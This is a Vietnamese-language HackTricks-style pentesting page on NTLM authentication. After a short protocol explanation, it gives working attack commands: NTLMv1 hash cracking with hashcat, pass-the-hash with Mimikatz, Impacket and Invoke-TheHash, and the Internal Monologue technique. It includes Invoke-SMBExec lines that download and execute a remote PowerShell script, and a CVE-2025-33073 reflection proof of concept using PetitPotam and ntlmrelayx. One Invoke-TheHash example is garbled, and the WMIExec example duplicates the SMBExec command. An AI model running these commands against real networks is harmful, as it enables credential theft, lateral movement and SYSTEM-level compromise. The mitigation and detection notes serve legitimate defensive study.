# NTLM

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Thông tin cơ bản

Trong các môi trường đang sử dụng **Windows XP và Server 2003** , các hàm băm LM (Lan Manager) được sử dụng, mặc dù ai cũng biết rằng chúng có thể dễ dàng bị xâm phạm. Một hàm băm LM cụ thể, `AAD3B435B51404EEAAD3B435B51404EE`, cho biết LM không được sử dụng; đây là hàm băm của chuỗi rỗng.

Theo mặc định, giao thức xác thực **Kerberos** là phương thức chính được sử dụng. NTLM (NT LAN Manager) được sử dụng trong một số trường hợp cụ thể: không có Active Directory, miền không tồn tại, Kerberos bị lỗi do cấu hình không chính xác hoặc khi kết nối bằng địa chỉ IP thay vì tên máy chủ hợp lệ.

Sự hiện diện của tiêu đề **"NTLMSSP"** trong các gói mạng cho biết đang diễn ra quá trình xác thực NTLM.

Một DLL cụ thể nằm tại `%windir%\Windows\System32\msv1\_0.dll` cung cấp khả năng hỗ trợ các giao thức xác thực LM, NTLMv1 và NTLMv2.

**Điểm chính**:

- Các hàm băm LM dễ bị tấn công và hàm băm LM rỗng (`AAD3B435B51404EEAAD3B435B51404EE`) cho biết LM không được sử dụng.
- Kerberos là phương thức xác thực mặc định; NTLM chỉ được sử dụng trong một số điều kiện nhất định.
- Có thể nhận biết các gói xác thực NTLM qua tiêu đề "NTLMSSP".
- Các giao thức LM, NTLMv1 và NTLMv2 được hỗ trợ bởi tệp hệ thống `msv1\_0.dll`.

## <span class="translation-source-anchor" id="lm-ntlmv1-and-ntlmv2"></span>LM, NTLMv1 và NTLMv2

Bạn có thể kiểm tra và cấu hình giao thức sẽ được sử dụng:

### <span class="translation-source-anchor" id="gui"></span>Giao diện đồ họa

Chạy _secpol.msc_ -> Chính sách cục bộ -> Tùy chọn bảo mật -> Bảo mật mạng: Mức xác thực LAN Manager. Có 6 mức (từ 0 đến 5).

![LM, NTLMv1 và NTLMv2 - Giao diện đồ họa: Chạy secpol.msc - Chính sách cục bộ - Tùy chọn bảo mật - Bảo mật mạng: Mức xác thực LAN Manager. Có 6 mức (từ 0 đến 5)](<../../images/image (919).png>)

### <span class="translation-source-anchor" id="registry"></span>Sổ đăng ký

Thao tác này sẽ đặt mức thành 5:

```
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa\ /v lmcompatibilitylevel /t REG_DWORD /d 5 /f
```

Các giá trị có thể có:

```
0 - Send LM & NTLM responses
1 - Send LM & NTLM responses, use NTLMv2 session security if negotiated
2 - Send NTLM response only
3 - Send NTLMv2 response only
4 - Send NTLMv2 response only, refuse LM
5 - Send NTLMv2 response only, refuse LM & NTLM
```

## <span class="translation-source-anchor" id="basic-ntlm-domain-authentication-scheme"></span>Lược đồ xác thực miền NTLM cơ bản

1. **Người dùng** nhập **thông tin xác thực** của mình
2. Máy khách **gửi yêu cầu xác thực** , kèm theo **tên miền** và **tên người dùng**
3. **Máy chủ** gửi **thử thách**
4. **Máy khách mã hóa** **thử thách** bằng cách dùng giá trị băm của mật khẩu làm khóa rồi gửi nó làm phản hồi
5. **Máy chủ gửi** cho **bộ điều khiển miền** **tên miền, tên người dùng, thử thách và phản hồi**. Nếu **không có** Active Directory nào được cấu hình hoặc tên miền trùng với tên máy chủ, thông tin xác thực sẽ được **kiểm tra cục bộ**.
6. **Bộ điều khiển miền kiểm tra xem mọi thứ có chính xác không** rồi gửi thông tin cho máy chủ

**Máy chủ** và **Bộ điều khiển miền** có thể tạo **Kênh bảo mật** thông qua máy chủ **Netlogon** , vì Bộ điều khiển miền biết mật khẩu của máy chủ (mật khẩu này nằm trong cơ sở dữ liệu **NTDS.DIT** ).

### <span class="translation-source-anchor" id="local-ntlm-authentication-scheme"></span>Lược đồ xác thực NTLM cục bộ

Quá trình xác thực giống như đã đề cập **ở trên, nhưng** **máy chủ** biết **giá trị băm của người dùng** đang cố xác thực, được lưu trong tệp **SAM** . Vì vậy, thay vì hỏi Bộ điều khiển miền, **máy chủ sẽ tự kiểm tra** xem người dùng có thể xác thực hay không.

### <span class="translation-source-anchor" id="ntlmv1-challenge"></span>Thử thách NTLMv1

**Độ dài thử thách là 8 byte** và **phản hồi dài 24 byte** .

**Giá trị băm NT (16 byte)** được chia thành **3 phần, mỗi phần 7 byte** (7B + 7B + (2B+0x00\*5)): **phần cuối được đệm bằng các số không**. Sau đó, **thử thách** được **mã hóa riêng biệt** bằng từng phần và các byte đã mã hóa **thu được** được **ghép lại**. Tổng cộng: 8B + 8B + 8B = 24 byte.

**Các vấn đề**:

- Thiếu **tính ngẫu nhiên**
- Có thể **tấn công riêng rẽ** 3 phần để tìm giá trị băm NT
- **DES có thể bị bẻ khóa**
- Khóa thứ 3 luôn gồm **5 số không**.
- Với **cùng một thử thách** , **phản hồi** sẽ **giống nhau**. Vì vậy, bạn có thể gửi cho nạn nhân chuỗi "**1122334455667788**" làm **thử thách** rồi tấn công phản hồi bằng **bảng rainbow được tính toán trước**.

### <span class="translation-source-anchor" id="ntlmv1-attack"></span>Tấn công NTLMv1

Ủy quyền không giới hạn ít phổ biến hơn trong các môi trường hiện đại, nhưng dịch vụ **Print Spooler** có thể truy cập vẫn có thể bị lợi dụng để buộc một máy chủ như vậy thực hiện xác thực.

Bạn có thể lợi dụng một số thông tin xác thực/phiên mà mình đã có trên AD để **yêu cầu máy in xác thực** với một **máy chủ nằm dưới quyền kiểm soát của bạn**. Sau đó, dùng `metasploit auxiliary/server/capture/smb` hoặc `responder`, bạn có thể **đặt thử thách xác thực thành 1122334455667788**, bắt lại lần thử xác thực và nếu nó dùng **NTLMv1** , bạn sẽ có thể **bẻ khóa nó**.\
Nếu bạn đang sử dụng `responder`, bạn có thể thử **dùng cờ `--lm`** để thử **hạ cấp** **xác thực**.\
_Lưu ý rằng để sử dụng kỹ thuật này, quá trình xác thực phải dùng NTLMv1 (NTLMv2 không phù hợp)._

Hãy nhớ rằng máy in sẽ dùng tài khoản máy tính trong quá trình xác thực, và tài khoản máy tính sử dụng **mật khẩu dài và ngẫu nhiên** mà bạn **có lẽ sẽ không thể bẻ khóa** bằng các **từ điển** thông thường. Tuy nhiên, quá trình xác thực **NTLMv1** **sử dụng DES** ([xem thêm tại đây](#ntlmv1-challenge)), vì vậy, bạn có thể bẻ khóa bằng một số dịch vụ chuyên bẻ khóa DES (chẳng hạn như [https://crack.sh/](https://crack.sh) hoặc [https://ntlmv1.com/](https://ntlmv1.com)).

### <span class="translation-source-anchor" id="ntlmv1-attack-with-hashcat"></span>Tấn công NTLMv1 bằng hashcat

NTLMv1 cũng có thể bị tấn công bằng [NTLMv1 Multi Tool](https://github.com/evilmog/ntlmv1-multi), công cụ này chuyển đổi các thông điệp NTLMv1 đã thu thập thành định dạng phù hợp với Hashcat.<sup>[[1]](#references)</sup>

Lệnh

```bash
python3 ntlmv1.py --ntlmv1 hashcat::DUSTIN-5AA37877:76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D:727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595:1122334455667788
```

sẽ cho ra kết quả sau:

```bash
['hashcat', '', 'DUSTIN-5AA37877', '76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D', '727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595', '1122334455667788']

Hostname: DUSTIN-5AA37877
Username: hashcat
Challenge: 1122334455667788
LM Response: 76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D
NT Response: 727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595
CT1: 727B4E35F947129E
CT2: A52B9CDEDAE86934
CT3: BB23EF89F50FC595

To Calculate final 4 characters of NTLM hash use:
./ct3_to_ntlm.bin BB23EF89F50FC595 1122334455667788

To crack with hashcat create a file with the following contents:
727B4E35F947129E:1122334455667788
A52B9CDEDAE86934:1122334455667788

To crack with hashcat:
./hashcat -m 14000 -a 3 -1 charsets/DES_full.charset --hex-charset hashes.txt ?1?1?1?1?1?1?1?1

To Crack with crack.sh use the following token
NTHASH:727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595
```

Tạo một tệp có nội dung:

```bash
727B4E35F947129E:1122334455667788
A52B9CDEDAE86934:1122334455667788
```

Chạy hashcat (tốt nhất là phân tán qua một công cụ như hashtopolis), vì nếu không, quá trình này sẽ mất vài ngày.

```bash
./hashcat -m 14000 -a 3 -1 charsets/DES_full.charset --hex-charset hashes.txt ?1?1?1?1?1?1?1?1
```

Trong trường hợp này, ta biết mật khẩu là password, nên sẽ gian lận để minh họa:

```bash
python ntlm-to-des.py --ntlm b4b9b02e6f09a9bd760f388b67351e2b
DESKEY1: b55d6d04e67926
DESKEY2: bcba83e6895b9d

echo b55d6d04e67926>>des.cand
echo bcba83e6895b9d>>des.cand
```

Bây giờ ta cần dùng các tiện ích hashcat để chuyển đổi những khóa DES đã bẻ được thành các phần của hàm băm NTLM:

```bash
./hashcat-utils/src/deskey_to_ntlm.pl b55d6d05e7792753
b4b9b02e6f09a9 # this is part 1

./hashcat-utils/src/deskey_to_ntlm.pl bcba83e6895b9d
bd760f388b6700 # this is part 2
```

Cuối cùng là phần cuối cùng:

```bash
./hashcat-utils/src/ct3_to_ntlm.bin BB23EF89F50FC595 1122334455667788

586c # this is the last part
```

Ghép chúng lại với nhau:

```bash
NTHASH=b4b9b02e6f09a9bd760f388b6700586c
```

### <span class="translation-source-anchor" id="ntlmv2-challenge"></span>Thử thách NTLMv2

**Độ dài thử thách là 8 byte** và **2 phản hồi được gửi đi**: một phản hồi dài **24 byte** , còn độ dài của **phản hồi kia** thì **thay đổi**.

**Phản hồi thứ nhất** được tạo bằng cách mã hóa **chuỗi** gồm **máy khách và miền** bằng **HMAC_MD5** , đồng thời dùng **khóa** là **hàm băm MD4** của **hàm băm NT**. Sau đó, **kết quả** được dùng làm **khóa** để mã hóa **thử thách** bằng **HMAC_MD5** . Sau đó, **thêm một thử thách máy khách dài 8 byte**. Tổng cộng: 24 B.

**Phản hồi thứ hai** được tạo bằng cách sử dụng **nhiều giá trị** (một thử thách máy khách mới, **dấu thời gian** để tránh **tấn công phát lại**...)

Nếu bạn có **tệp PCAP chứa một phiên trao đổi xác thực thành công**, hãy trích xuất miền, tên người dùng, thử thách máy chủ và phản hồi NTLMv2, định dạng bản ghi để dùng với Hashcat, rồi sử dụng chế độ `5600` để thử khôi phục mật khẩu. Hướng dẫn thực hành được lưu trữ vẫn giữ nguyên quy trình trích xuất các trường gói tin, trong khi các ví dụ của Hashcat mô tả định dạng hiện được chấp nhận.<sup>[[2]](#references)[[7]](#references)</sup>

## <span class="translation-source-anchor" id="pass-the-hash"></span>Tấn công chuyển tiếp hàm băm

**Khi đã có mã băm của nạn nhân**, bạn có thể dùng nó để **mạo danh** nạn nhân.\
Bạn cần dùng một **công cụ** để **thực hiện** **xác thực NTLM bằng** **mã băm** đó, **hoặc** bạn có thể tạo một **sessionlogon** mới và **chèn** **mã băm** đó vào bên trong **LSASS**, để khi bất kỳ **quá trình xác thực NTLM nào được thực hiện**, **mã băm đó sẽ được sử dụng.** Đây là cách mà mimikatz thực hiện.

**Xin lưu ý rằng bạn cũng có thể thực hiện các cuộc tấn công Pass-the-Hash bằng tài khoản máy tính.**

### **Mimikatz**

**Cần chạy với quyền quản trị viên**

```bash
Invoke-Mimikatz -Command '"sekurlsa::pth /user:username /domain:domain.tld /ntlm:NTLMhash /run:powershell.exe"'
```

Thao tác này khởi chạy một tiến trình dưới tài khoản người dùng cục bộ hiện tại, trong khi LSASS liên kết thông tin xác thực được cung cấp với phiên đăng nhập mạng đi. Sau đó, bạn có thể truy cập tài nguyên mạng với tư cách người dùng được cung cấp, tương tự như `runas /netonly`, mà không cần biết mật khẩu dạng văn bản thuần.

### <span class="translation-source-anchor" id="pass-the-hash-from-linux"></span>Pass-the-Hash từ Linux

Bạn có thể thực thi mã trên các máy Windows bằng Pass-the-Hash từ Linux.\
[**Xem các ví dụ thực hành thực thi Pass-the-Hash bằng Impacket PsExec.**](../lateral-movement/psexec-and-winexec.md#impacket-psexecpy-psexec-like)

### <span class="translation-source-anchor" id="impacket-windows-compiled-tools"></span>Các công cụ Impacket đã biên dịch cho Windows

Bạn có thể tải xuống[ các tệp nhị phân Impacket dành cho Windows tại đây](https://github.com/ropnop/impacket_static_binaries/releases/tag/0.9.21-dev-binaries).

- **psexec_windows.exe** `C:\AD\MyTools\psexec_windows.exe -hashes ":b38ff50264b74508085d82c69794a4d8" svcadmin@dcorp-mgmt.my.domain.local`
- **wmiexec.exe** `wmiexec_windows.exe -hashes ":b38ff50264b74508085d82c69794a4d8" svcadmin@dcorp-mgmt.dollarcorp.moneycorp.local`
- **atexec.exe** (Trong trường hợp này, bạn cần chỉ định một lệnh; cmd.exe và powershell.exe không hợp lệ để mở một trình bao tương tác)`C:\AD\MyTools\atexec_windows.exe -hashes ":b38ff50264b74508085d82c69794a4d8" svcadmin@dcorp-mgmt.dollarcorp.moneycorp.local 'whoami'`
- Còn nhiều tệp nhị phân Impacket khác...

### Invoke-TheHash

Bạn có thể lấy các tập lệnh PowerShell tại đây: [https://github.com/Kevin-Robertson/Invoke-TheHash](https://github.com/Kevin-Robertson/Invoke-TheHash)<sup>[[3]](#references)</sup>

#### Invoke-SMBExec

```bash
Invoke-SMBExec -Target dcorp-mgmt.my.domain.local -Domain my.domain.local -Username username -Hash b38ff50264b74508085d82c69794a4d8 -Command 'powershell -ep bypass -Command "iex(iwr http://172.16.100.114:8080/pc.ps1 -UseBasicParsing)"' -verbose
```

#### Invoke-WMIExec

```bash
Invoke-SMBExec -Target dcorp-mgmt.my.domain.local -Domain my.domain.local -Username username -Hash b38ff50264b74508085d82c69794a4d8 -Command 'powershell -ep bypass -Command "iex(iwr http://172.16.100.114:8080/pc.ps1 -UseBasicParsing)"' -verbose
```

#### Invoke-SMBClient

```bash
Invoke-SMBClient -Domain dollarcorp.moneycorp.local -Username svcadmin -Hash b38ff50264b74508085d82c69794a4d8 [-Action Recurse] -Source \\dcorp-mgmt.my.domain.local\C$\ -verbose
```

#### Invoke-SMBEnum

```bash
Invoke-SMBEnum -Domain dollarcorp.moneycorp.local -Username svcadmin -Hash b38ff50264b74508085d82c69794a4d8 -Target dcorp-mgmt.dollarcorp.moneycorp.local -verbose
```

#### Invoke-TheHash

Hàm này kết hợp các chế độ ở trên. Bạn có thể chỉ định **nhiều máy chủ**, loại trừ các mục tiêu được chọn và chọn _SMBExec, WMIExec, SMBClient,_ hoặc _SMBEnum_. Nếu bạn chọn **SMBExec** hoặc **WMIExec** mà không có tham số _**Command**_ , công cụ chỉ kiểm tra xem bạn có đủ quyền hay không.

```
Invoke-TheHash -Type WMIExec -Target 192.168.100.0/24 -TargetExclude 192.168.100.50 -Username Administ -ty    h F6F38B793DB6A94BA04A52F1D3EE92F0
```

### <span class="translation-source-anchor" id="evil-winrm-pass-the-hash"></span>[Pass-the-Hash với Evil-WinRM](../../network-services-pentesting/5985-5986-pentesting-winrm.md#using-evil-winrm)

### <span class="translation-source-anchor" id="windows-credentials-editor-wce"></span>Trình chỉnh sửa thông tin xác thực Windows (WCE)

**Cần chạy với quyền quản trị viên**

Công cụ này thực hiện chức năng tương tự mimikatz (sửa đổi bộ nhớ LSASS).

```
wce.exe -s <username>:<domain>:<hash_lm>:<hash_nt>
```

### <span class="translation-source-anchor" id="manual-windows-remote-execution-with-username-and-password"></span>Thực thi từ xa Windows thủ công bằng tên người dùng và mật khẩu


{{#ref}}
../lateral-movement/
{{#endref}}

## <span class="translation-source-anchor" id="extracting-credentials-from-a-windows-host"></span>Trích xuất thông tin xác thực từ máy chủ Windows

Để biết thêm thông tin, xem [**Đánh cắp thông tin xác thực Windows**](../stealing-credentials/README.md).

## <span class="translation-source-anchor" id="internal-monologue-attack"></span>Tấn công Internal Monologue

Tấn công Internal Monologue là một kỹ thuật trích xuất thông tin xác thực bí mật, cho phép kẻ tấn công lấy các mã băm NTLM từ máy của nạn nhân **mà không tương tác trực tiếp với tiến trình LSASS**. Không giống Mimikatz, vốn đọc mã băm trực tiếp từ bộ nhớ và thường bị các giải pháp bảo mật thiết bị đầu cuối hoặc Credential Guard chặn, cuộc tấn công này tận dụng **các lệnh gọi cục bộ đến gói xác thực NTLM (MSV1_0) thông qua Giao diện Nhà cung cấp Hỗ trợ Bảo mật (SSPI)**. Kẻ tấn công trước tiên **hạ cấp các thiết lập NTLM** (ví dụ: LMCompatibilityLevel, NTLMMinClientSec, RestrictSendingNTLMTraffic) để đảm bảo NetNTLMv1 được cho phép. Sau đó, chúng mạo danh các mã thông báo người dùng hiện có lấy được từ những tiến trình đang chạy và kích hoạt xác thực NTLM cục bộ để tạo phản hồi NetNTLMv1 bằng một thử thách đã biết.<sup>[[4]](#references)</sup>

Sau khi thu thập các phản hồi NetNTLMv1 này, kẻ tấn công có thể nhanh chóng khôi phục các mã băm NTLM ban đầu bằng **bảng rainbow được tính toán trước**, từ đó tạo điều kiện cho các cuộc tấn công Pass-the-Hash tiếp theo để di chuyển ngang. Điều quan trọng là Tấn công Internal Monologue vẫn bí mật vì không tạo lưu lượng mạng, chèn mã hay kích hoạt kết xuất bộ nhớ trực tiếp, khiến người phòng thủ khó phát hiện hơn so với các phương pháp truyền thống như Mimikatz.

Nếu NetNTLMv1 không được chấp nhận do các chính sách bảo mật được áp dụng, kẻ tấn công có thể không lấy được phản hồi NetNTLMv1.

Để xử lý trường hợp này, công cụ Internal Monologue đã được cập nhật: Công cụ tự động lấy mã thông báo máy chủ bằng `AcceptSecurityContext()` để vẫn **thu thập phản hồi NetNTLMv2** nếu NetNTLMv1 thất bại. Dù NetNTLMv2 khó bẻ khóa hơn nhiều, nó vẫn mở ra khả năng thực hiện tấn công chuyển tiếp hoặc dò vét cạn ngoại tuyến trong một số trường hợp hạn chế.

Có thể tìm thấy PoC tại **[https://github.com/eladshamir/Internal-Monologue](https://github.com/eladshamir/Internal-Monologue)**.<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="ntlm-relay-and-responder"></span>Chuyển tiếp NTLM và Responder

**Xem hướng dẫn chi tiết hơn về cách thực hiện các cuộc tấn công đó tại đây:**


{{#ref}}
../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
{{#endref}}

## <span class="translation-source-anchor" id="parse-ntlm-challenges-from-a-network-capture"></span>Phân tích các thử thách NTLM từ bản ghi lưu lượng mạng

**Bạn có thể sử dụng** [**https://github.com/mlgualtieri/NTLMRawUnHide**](https://github.com/mlgualtieri/NTLMRawUnHide)

## <span class="translation-source-anchor" id="ntlm--kerberos-reflection-via-serialized-spns-cve-2025-33073"></span>NTLM và Kerberos *phản chiếu* qua SPN được tuần tự hóa (CVE-2025-33073)

Windows có một số biện pháp giảm thiểu nhằm ngăn chặn các cuộc tấn công *phản chiếu* , trong đó hoạt động xác thực NTLM (hoặc Kerberos) bắt nguồn từ một máy chủ bị chuyển tiếp ngược lại chính máy chủ **đó** để giành đặc quyền SYSTEM.  

Microsoft đã vô hiệu hóa hầu hết các chuỗi tấn công công khai bằng MS08-068 (SMB→SMB), MS09-013 (HTTP→SMB), MS15-076 (DCOM→DCOM) và các bản vá về sau, tuy nhiên **CVE-2025-33073** cho thấy vẫn có thể vượt qua các biện pháp bảo vệ bằng cách khai thác cách **máy khách SMB cắt ngắn Tên chính dịch vụ (SPN)** chứa thông tin đích *được tuần tự hóa* (marshalled).<sup>[[5]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="tldr-of-the-bug"></span>Tóm tắt lỗi
1. Kẻ tấn công đăng ký một **bản ghi DNS A** có nhãn mã hóa một SPN được tuần tự hóa — ví dụ:
   `srv11UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA → 10.10.10.50`
2. Nạn nhân bị ép xác thực tới tên máy chủ đó (PetitPotam, DFSCoerce, v.v.).
3. Khi máy khách SMB truyền chuỗi đích `cifs/srv11UWhRCAAAAA…` tới `lsasrv!LsapCheckMarshalledTargetInfo`, lệnh gọi `CredUnmarshalTargetInfo` sẽ **loại bỏ** blob đã tuần tự hóa, chỉ còn lại **`cifs/srv1`**.
4. `msv1_0!SspIsTargetLocalhost` (hoặc thành phần tương đương của Kerberos) giờ xem đích là *localhost* vì phần tên máy chủ ngắn khớp với tên máy tính (`SRV1`).
5. Do đó, máy chủ đặt `NTLMSSP_NEGOTIATE_LOCAL_CALL` và đưa **mã thông báo truy cập SYSTEM của LSASS** vào ngữ cảnh (với Kerberos, một khóa phiên con được đánh dấu SYSTEM sẽ được tạo).
6. Chuyển tiếp xác thực đó bằng `ntlmrelayx.py` **hoặc** `krbrelayx.py` sẽ cấp toàn quyền SYSTEM trên cùng máy chủ.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="quick-poc"></span>PoC nhanh
```bash
# Add malicious DNS record
dnstool.py -u 'DOMAIN\\user' -p 'pass' 10.10.10.1 \
          -a add -r srv11UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA \
          -d 10.10.10.50

# Trigger authentication
PetitPotam.py -u user -p pass -d DOMAIN \
             srv11UWhRCAAAAAAAAAAAAAAAAA… TARGET.DOMAIN.LOCAL

# Relay listener (NTLM)
ntlmrelayx.py -t TARGET.DOMAIN.LOCAL -smb2support

# Relay listener (Kerberos) – remove NTLM mechType first
krbrelayx.py -t TARGET.DOMAIN.LOCAL -smb2support
```

### <span class="translation-source-anchor" id="patch--mitigations"></span>Bản vá và biện pháp giảm thiểu
* Bản vá KB cho **CVE-2025-33073** bổ sung kiểm tra trong `mrxsmb.sys::SmbCeCreateSrvCall`, chặn mọi kết nối SMB có đích chứa thông tin được tuần tự hóa (`CredUnmarshalTargetInfo` ≠ `STATUS_INVALID_PARAMETER`).<sup>[[5]](#references)[[6]](#references)</sup>
* Bắt buộc **ký SMB** trên các đích chuyển tiếp SMB. Với các đích khác, hãy đánh giá yêu cầu ký riêng của giao thức đó hoặc yêu cầu Bảo vệ mở rộng, cùng cấp độ bản vá; chỉ riêng việc ký SMB không quyết định được liệu có thể chuyển tiếp WinRM qua HTTPS hay không.
* Giám sát các bản ghi DNS có dạng giống `*<base64>...*` và chặn các phương thức ép xác thực (PetitPotam, DFSCoerce, AuthIP...).

### <span class="translation-source-anchor" id="detection-ideas"></span>Ý tưởng phát hiện
* Bản ghi bắt gói mạng có `NTLMSSP_NEGOTIATE_LOCAL_CALL` trong đó IP máy khách ≠ IP máy chủ.
* Thông điệp Kerberos AP-REQ chứa khóa phiên con và principal máy khách trùng với tên máy chủ.
* Các lần đăng nhập SYSTEM trong sự kiện Windows 4624/4648, ngay sau đó là các lần ghi SMB từ xa trên cùng máy chủ.<sup>[[5]](#references)</sup>

Tên DNS chứa thông tin đích đã tuần tự hóa cũng có thể hướng xác thực bị ép buộc tới kẻ tấn công để thực hiện **chuyển tiếp xuyên giao thức** đến điểm cuối đăng ký web AD CS. Đây là kết quả riêng biệt với kiểu phản chiếu trên cùng máy chủ: cần đánh giá riêng [các điều kiện đăng ký ESC8](../active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8), quyền ghi DNS, đường dẫn ép xác thực và cấp độ bản vá của đích.

Để xem biến thể phản chiếu cục bộ **tháng 3 năm 2026** khai thác **các cổng SMB tùy ý** và **tái sử dụng kết nối TCP** để đạt được `NT AUTHORITY\SYSTEM`, xem:

{{#ref}}
../windows-local-privilege-escalation/local-ntlm-reflection-via-smb-arbitrary-port.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo
- [1] [evilmog/ntlmv1-multi – Bộ công cụ đa năng NTLMv1](https://github.com/evilmog/ntlmv1-multi)
- [2] [Ví dụ về hash của Hashcat – NetNTLMv2 (chế độ 5600)](https://hashcat.net/wiki/doku.php?id=example_hashes)
- [3] [Kevin-Robertson/Invoke-TheHash – Các tiện ích Pass the Hash cho PowerShell](https://github.com/Kevin-Robertson/Invoke-TheHash)
- [4] [Tấn công Internal Monologue: Trích xuất mã băm NTLM mà không cần chạm vào LSASS](https://github.com/eladshamir/Internal-Monologue)
- [5] [NTLM Reflection đã chết, NTLM Reflection muôn năm!](https://www.synacktiv.com/en/publications/ntlm-reflection-is-dead-long-live-ntlm-reflection-an-in-depth-analysis-of-cve-2025)
- [6] [MSRC – CVE-2025-33073](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2025-33073)
- [7] [Crack mã băm NTLMv2 – 801Labs (Internet Archive)](https://web.archive.org/web/20211206031936/http://www.801labs.org/research-portal/post/cracking-an-ntlmv2-hash/)

{{#include ../../banners/hacktricks-training.md}}
